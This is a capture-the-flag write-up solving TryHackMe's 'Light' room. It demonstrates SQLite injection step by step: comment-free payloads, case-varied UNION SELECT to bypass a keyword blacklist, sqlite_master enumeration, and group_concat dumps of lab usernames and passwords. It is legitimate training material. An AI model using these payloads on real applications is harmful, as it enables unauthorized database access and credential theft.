# TryHackMe — Light | Write-up

Hi there!

Another easy CTF challenge from TryHackMe! This time, we're solving **Light**.

**Room:** [Light - TryHackMe](<link>)

Before starting, you should have a basic understanding of SQL injection (SQLi), especially how SQL queries work and how user input can affect them.

### What is SQL Injection?

SQL injection happens when an application handles user input unsafely and includes it directly in an SQL query.

An attacker can exploit this behavior to manipulate the original query, execute unintended SQL statements, and potentially retrieve sensitive information from the database.

Now, let's get started!

## 1. Initial Access & Understanding the Application

The challenge provides us with an IP address and a port to connect to.

We can use Netcat:

```bash
nc <MACHINE-IP> 1337
```

And we get the following:

```text
Welcome to the Light database!
Please enter your username: smokey
Password: vYQ5ngPpw8AdUmL
```

Interesting!

It seems that the application takes a username as input and returns its corresponding password.

This gives us a good starting point: we need to understand how the application handles our input and whether we can manipulate its SQL query.

## 2. Identifying the SQL Injection

Let's start with a simple SQL injection payload:

```sql
' OR 1=1 --
```

But we immediately get an interesting response:

```text
For strange reasons I can't explain, any input containing /*, -- or, %0b is not allowed :)
```

It seems that the application uses a blacklist to filter some characters and SQL comment sequences.

However, this doesn't mean that SQL injection is impossible!

Let's try another payload without using comments:

```sql
' AND 1=2
```

And we get:

```text
Error: unrecognized token: "' LIMIT 30"
```

This error gives us an interesting clue about how the original query might be structured.

It seems that our input is being inserted into a query similar to:

```sql
SELECT password
FROM users
WHERE username = '<USER-INPUT>'
LIMIT 30;
```

Our payload changes the query into something similar to:

```sql
SELECT password
FROM users
WHERE username = '' AND 1=2 ' LIMIT 30;
```

The problem is that we still have an unmatched quote before `LIMIT 30`, which causes the SQL syntax error.

So, we need to find a way to manipulate the query while keeping its syntax valid.

## 3. Exploitation — Understanding the Injection

After trying different approaches, I found that we can use SQLite's concatenation operator `||` to manipulate the condition.

Let's try:

```sql
' || username LIKE '%
```

And we get:

```text
Password: tF8tj2o94WE4LKC
```

Great!

Our input is now being interpreted as part of the SQL query instead of just being treated as a username.

The important thing here is that we managed to keep the SQL syntax valid without using the blocked comment sequences.

Now that we have confirmed the injection, let's start exploring the database.

## 4. Database Enumeration

Since this challenge uses SQLite, we can use its system table, `sqlite_master`, to enumerate database objects.

### Step 1 — Finding the tables

Let's start by retrieving the table names:

```sql
' UNION SELECT tbl_name
FROM sqlite_master
WHERE type='table
```

The application returns:

```text
Password: admintable
```

Interesting! We found a table named `admintable`.

The challenge asks us to retrieve the administrator's username and password, so this table is definitely worth investigating.

### Step 2 — Retrieving the administrator's credentials

Let's first retrieve the administrator's username:

```sql
' UNION SELECT username
FROM admintable
WHERE password LIKE '%
```

Result:

```text
Password: TryHackMeAdmin
```

Now that we have the username, let's retrieve its password:

```sql
' UNION SELECT password
FROM admintable
WHERE username='TryHackMeAdmin
```

Result:

```text
Password: mamZtAuMlrsEy5bp6q17
```

And we have the administrator's credentials!

**Note:** You might have noticed that I'm using `UNION` and `SELECT` with mixed capitalization in some payloads.

This is because the application blocks certain SQL keywords using a blacklist. In this particular challenge, changing the capitalization allows us to bypass that case-sensitive filtering.

SQL keywords themselves are case-insensitive in SQLite, so `UNION`, `Union`, and `union` have the same meaning.

## 5. Enumerating the Entire Database

At this point, we already have the administrator's credentials, but I wanted to explore the database a little further.

One interesting limitation is that the application returns only one column and one result at a time.

So, what if we want to retrieve multiple rows in a single response?

This is where SQLite's `group_concat()` function becomes useful.

`group_concat()` combines values from multiple rows into a single string, separating them with commas by default.

### Step 1 — Retrieve all table names

Instead of retrieving tables one by one, we can use:

```sql
' UniOn SeLeCt group_concat(tbl_name)
FROM sqlite_master
WHERE type='table
```

Result:

```text
Password: usertable,admintable
```

Great! We now know that the database contains two tables:

- `usertable`
- `admintable`

### Step 2 — Understanding the table structure

We can also retrieve their creation statements using SQLite's `sql` column:

```sql
' UniOn SeLeCt group_concat(sql)
FROM sqlite_master
WHERE type='table
```

Result:

```sql
CREATE TABLE usertable (
    id INTEGER PRIMARY KEY,
    username TEXT,
    password INTEGER
),
CREATE TABLE admintable (
    id INTEGER PRIMARY KEY,
    username TEXT,
    password INTEGER
)
```

Both tables contain three columns:

- `id`
- `username`
- `password`

Now let's see what's stored inside them!

### Step 3 — Retrieving all usernames

First, let's enumerate the usernames from `usertable`:

```sql
' Union Select group_concat(username)
From usertable
Where username like '%
```

Result:

```text
Password: alice,rob,john,michael,smokey,hazel,ralph,steve
```

### Step 4 — Retrieving all user passwords

Now, let's retrieve their passwords:

```sql
' Union Select group_concat(password)
From usertable
Where username like '%
```

Result:

```text
Password: tF8tj2o94WE4LKC,yAn4fPaF2qpCKpR,e74tqwRh2oApPo6,7DV4dwA0g5FacRe,vYQ5ngPpw8AdUmL,EcSuU35WlVipjXG,YO1U9O1m52aJImA,WObjufHX1foR8d7
```

Finally, let's check the administrator table:

```sql
' Union Select group_concat(password)
From admintable
Where username like '%
```

And there it is!

```text
Password: mamZtAuMlrsEy5bp6q17,THM{flag}
```

We found the flag inside the administrator's password column!

## Conclusion

And that's it! We successfully solved the Light challenge.

This was a nice little challenge to practise SQL injection, especially when dealing with blacklists and SQLite databases.

Here are some of the things we learned:

- How to identify SQL injection through application responses and SQL errors.
- How to manipulate SQL queries using SQLite's concatenation operator.
- How to bypass a case-sensitive keyword blacklist.
- How to enumerate database tables using `sqlite_master`.
- How to use `UNION SELECT` to retrieve data.
- How to use `group_concat()` to retrieve multiple rows in a single response.

I hope you found this write-up helpful!

See you in the next one!